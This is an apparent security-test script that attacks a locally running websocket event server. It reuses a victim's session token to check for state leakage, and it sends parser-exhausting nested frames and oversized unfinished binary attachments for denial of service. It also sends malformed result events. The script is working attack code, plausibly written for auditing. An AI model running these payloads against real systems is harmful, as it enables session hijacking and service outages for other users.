import asyncio, json, time, sys, uuid
import websocket  # websocket-client
from rawlib import *
from t2_hostile import rpc
S_ = S
def ws_connect(token=""):
    ws = websocket.create_connection("ws://localhost:8951/_event/?EIO=4&transport=websocket", origin="http://localhost:8951", timeout=5)
    ws.recv()
    ws.send("40/_event," + json.dumps({"token": token, "page": str(uuid.uuid4()), "event": {"name": S_ + ".hydrate_and_load", "payload": {"hashes": []}, "router_data": {"pathname": "/"}}}))
    time.sleep(0.5)
    return ws
def drain(ws, t=0.5):
    out = []; ws.settimeout(t)
    try:
        while True: out.append(ws.recv())
    except Exception as e: out.append("<%s>" % type(e).__name__)
    return out

async def main():
    v = await Client("victim").connect()
    await rpc(v, "inc")
    print("baseline", await rpc(v, "stats"))
    # N: attacker connects with victim token
    ws = ws_connect(v.token)
    msgs = drain(ws)
    newtok = [m for m in msgs if "new_token" in str(m)]
    leaked = [m for m in msgs if '"count_rx_state_": 1' in str(m) or '"count_rx_state_":1' in str(m)]
    print("N: connect with victim token -> new_token issued:", bool(newtok), "victim count leaked:", bool(leaked))
    ws.close()
    # U1: deep nesting
    for depth in (1000, 100000, 400000):
        ws = ws_connect()
        drain(ws)
        frame = '42/_event,["event",{"name":"x","payload":{"a":' + "[" * depth + "]" * depth + "}}]"
        t = time.time()
        try:
            ws.send(frame); r = drain(ws, 2)
        except Exception as e: r = ["send exc %r" % e]
        print(f"U1 depth={depth} frame={len(frame)}B -> {str(r)[-120:]} victim rpc:", (await rpc(v, "inc"))[1])
        try: ws.close()
        except Exception: pass
    # U2: binary attachments claimed, never completed
    ws = ws_connect(); drain(ws)
    ws.send('451000000-/_event,["event",{"name":"x","payload":{"a":{"_placeholder":true,"num":0}}}]')
    blob = b"\x00" * 900000
    t = time.time(); sent = 0
    try:
        for i in range(400):
            ws.send_binary(blob); sent += 1
    except Exception as e:
        print("U2 send exc", repr(e)[:100])
    print(f"U2 sent {sent} x 0.9MB binary attachments in {time.time()-t:.1f}s; stats:", await rpc(v, "stats", timeout=30))
    ws.close(); await asyncio.sleep(2)
    print("U2 after close:", await rpc(v, "stats", timeout=30))
    # on_result garbage
    await v.sio.emit("result", {"rid": "nope", "json": "1"}, namespace="/_event")
    await v.sio.emit("result", {"rid": ["x"]}, namespace="/_event")
    await v.sio.emit("result", "zzz", namespace="/_event")
    print("on_result garbage ok:", (await rpc(v, "inc"))[1])
    await v.close()
asyncio.run(main())
